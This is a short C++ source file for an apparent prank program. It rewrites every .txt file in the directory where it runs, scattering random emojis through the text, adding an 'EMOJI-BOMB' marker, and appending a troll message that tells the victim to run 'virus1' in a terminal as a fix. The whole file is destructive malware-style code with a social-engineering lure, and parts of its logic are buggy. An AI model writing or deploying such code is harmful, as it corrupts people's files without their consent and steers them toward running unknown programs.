#include <iostream>
#include <string>
#include <cstdio>
#include <cstdlib>
#include <ctime>
#include <dirent.h>
using namespace std;

int main() {
    srand(time(0));
    string emojis[5] = {"😂", "🤡", "💀", "🔥", "💩"};
    string folder = ".";

    DIR* dir = opendir(folder.c_str());
    if (!dir) return 1;

    struct dirent* entry;
    while ((entry = readdir(dir)) != NULL) {
        string name = entry->d_name;
        if (name.size() < 4 || name.substr(name.size() - 4) != ".txt") continue;

        FILE* in = fopen(name.c_str(), "r");
        if (!in) continue;

        string content = "";
        char buffer[1024];
        while (fgets(buffer, sizeof(buffer), in)) content += buffer;
        fclose(in);

        // strip old marker + troll message
        if (content.find("[EMOJI-BOMB]\n") == 0) content = content.substr(12);
        int pos = content.find("\n-----\n");
        if (pos != string::npos) content = content.substr(0, pos);

        // add one emoji next to every space
        string bombed = "";
        for (int i = 0; i < content.size(); i++) {
            if (content[i] == ' ') {
                bombed += emojis[rand() % 5];
                bombed += ' ';
            } else {
                bombed += content[i];
            }
        }

        FILE* out = fopen(name.c_str(), "w");
        fprintf(out, "[EMOJI-BOMB]\n%s\n-----\nTO FIX: RUN THIS IN TERMINAL:\nvirus1\n-----\n", bombed.c_str());
        fclose(out);

        cout << "BOOM " << name << "\n";
    }
    closedir(dir);
    return 0;
}